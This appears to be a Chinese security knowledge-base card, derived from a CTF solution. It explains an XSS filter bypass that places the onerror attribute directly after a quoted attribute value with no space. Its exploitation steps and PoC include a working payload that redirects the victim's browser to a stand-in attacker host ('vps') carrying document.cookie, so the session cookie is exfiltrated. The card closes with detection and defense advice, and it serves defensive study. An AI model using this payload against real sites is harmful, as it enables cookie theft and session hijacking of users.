---
id: web-generic-xss-onerror-no-space-quote-separator-bypass
title: XSS 过滤只拦带空格的 onerror/onload：用引号闭合紧贴事件属性（<img src=""onerror=...>）省略空格绕过
type: scenario
domain: web
path: web/generic/xss
technique: xss-onerror-no-space-quote-separator-bypass
tags:
- xss
- bypass
- filter
- onerror
- onload
- no-space
- html-parser
- quotation-close
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1362
  verified_at: '2026-12-18T14:31:34+08:00'
  notes: '已对照原文全文及全部31张图片核对：图15/16/17 分别报 Bad words found: ) <script、onerror、onload，原文称过滤的是空格+onerror，故构造 <img src=""onerror="document.location=''http://vps/?a=''+document.cookie"> 无空格写法，图18 成功外带含 FLAG_XSSME 的 cookie；卡片原理（引号值后直接接属性名仍可解析）、PoC 与原文一致；原文为靶场题解，卡片已泛化为通用过滤绕过场景，无题目/赛事名称；dedup 首候选均为 related（其它绕过，cosine 0.88~0.91），非同 sink。'
url: /docs/web/generic/xss/web-generic-xss-onerror-no-space-quote-separator-bypass/
draft: false
kb_aliases:
- onerror 无空格绕过
- 空格+onerror 过滤绕过
- src=""onerror
- 引号闭合事件属性
- 属性间无空格分隔
---

## 一句话结论

当 XSS 过滤黑白名单只匹配“空格 + onerror / onload”这类带前导空白的写法时，让属性值的结尾引号后面直接紧跟 `onerror=`（中间不加空格）：`<img src=""onerror="document.location='http://vps/?a='+document.cookie">`，浏览器仍按合法 HTML 解析出新的事件属性并执行脚本。

## 原理

- HTML5 分词器在「attribute value (quoted)」状态遇到引号结束后，进入「after attribute value (quoted)」状态：下一个字符若是空格才等待属性名；若是其它字符（如 `o`），规范要求报一个 parse error 并把它当成新属性名的第一个字符处理（reconsume in before attribute name state）。因此引号值后无需空白也能开新属性。
- 过滤规则常见的写法是正则找 `" onerror"` 或 `\sonerror`（要求前面有空白字符）——`src=""onerror=` 中 `onerror` 前面是引号不是空格，匹配不到。
- 同理可用于 `onload`、`onfocus` 等被同类规则拦的事件属性。

## 触发条件

- 用户输入被拼进 HTML 属性/标签上下文（如站内消息、留言旁显示 `<img src="...">` 的渲染点），可控制到标签内部。
- 过滤是对“空格 + 关键字”模式的匹配（而非 HTML 解析器级清洗）：如 `preg_match('/\sonerror/i')` 或替换 ` onerror`。

## 利用步骤

1. 用常规 `<img src=x onerror=alert(1)>` 测试：被过滤/被删（说明规则命中“空格+onerror”）。
2. 改成无空格形式：属性值以引号闭合，紧跟事件属性名。
3. 把 `alert` 换成打 cookie/外带 payload：`<img src=""onerror="document.location='http://vps/?a='+document.cookie">`。
4. 受害者（管理员）浏览页面时触发，攻击者 VPS 收到带 cookie 的请求。

## PoC

```html
<!-- 被过滤的常规写法 -->
<img src=x onerror=alert(1)>

<!-- 绕过：src 引号值后无空格直接接 onerror -->
<img src=""onerror="document.location='http://vps/?a='+document.cookie">
```

## 变体与关联

- 变体：用 `/` 分隔属性（`<img/src=x/onerror=...>`）、换行/tab、单引号闭合（`<img src=''onerror=...>`）、反引号属性值等。
- 关联：空格过滤相关的其它绕过 [[web-generic-xss-keyword-tag-split-blacklist-order]]、[[web-generic-xss-attribute-reflection-onauxclick-backtick-bypass]]、[[web-generic-xss-shortest-payload-script-src-idn-domain]]（无空格 `/` 分隔）。
- 限制：如果过滤是 HTML 解析器级清洗（DOMPurify/HTMLPurifier）或输出做了属性上下文编码，本绕过无效；仅对字符串/正则类“空格+onerror”过滤有效。

## 检测与防御

- 检测：审计过滤代码是否用 `\s` + 事件名正则；测试用例应覆盖引号闭合无空格变体、`/` 分隔变体。
- 防御：不要用字符串黑名单做 XSS 防护；输出按上下文编码（属性值 HTML 实体编码）；使用成熟的 HTML sanitizer（DOMPurify/OWASP Java HTML Sanitizer）并加 CSP。
